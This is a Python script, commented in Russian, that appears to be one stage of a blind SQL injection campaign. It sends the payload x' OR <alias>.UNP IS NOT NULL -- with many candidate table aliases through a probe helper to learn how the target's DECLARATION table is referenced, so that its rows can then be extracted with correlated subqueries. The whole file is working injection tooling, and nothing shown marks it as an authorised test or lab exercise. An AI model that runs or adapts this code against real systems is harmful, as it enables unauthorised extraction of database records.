"""Определение области видимости внешнего запроса (F-14).

Колонка UNP доступна в условии (`x' OR UNP IS NOT NULL --` → истина), значит
внешний запрос выбирает из таблицы с такой колонкой. Чтобы считать её строки
коррелированным подзапросом, нужно знать, как таблица названа во внешнем
запросе: алиас (`t.UNP`) или имя (`DECLARATION.UNP`).

    python3 scope.py           → data/grp/scope.json
"""
import json
import os
import sys
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from extract import probe_payload  # noqa: E402

ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', '..'))
DATA = os.path.join(ROOT, 'data', 'grp')

ALIASES = list('abcdefghijklmnopqrstuvwxyz')
ALIASES += ['t1', 't2', 'tt', 'tbl', 'tab', 'dec', 'decl', 'per', 'grp', 'unp', 'u1', 'a1', 'x1', 'd1']
NAMES = ['DECLARATION']


def probe(ref):
    payload = "x' OR %s.UNP IS NOT NULL --" % ref
    ok, elapsed, st, size = probe_payload(payload)
    return ref, ok, round(elapsed, 2), st, size


def main():
    refs = ALIASES + NAMES
    with ThreadPoolExecutor(max_workers=4) as pool:
        results = list(pool.map(probe, refs))

    hits = []
    for ref, ok, elapsed, st, size in results:
        if ok:
            hits.append(ref)
            print('+ %-12s истина  %.2f s' % (ref, elapsed))
    if not hits:
        print('ни один алиас не подошёл')

    out = {
        'generatedAt': '2026-12-20',
        'step': 'scope',
        'hits': hits,
        'results': [
            {'ref': r, 'observed': 'истина' if ok else 'ложь',
             'seconds': e, 'status': s, 'bytes': b}
            for r, ok, e, s, b in results
        ],
    }
    path = os.path.join(DATA, 'scope.json')
    with open(path, 'w', encoding='utf8') as fh:
        json.dump(out, fh, ensure_ascii=False, indent=1)
    print('записано: %s' % path)


if __name__ == '__main__':
    main()
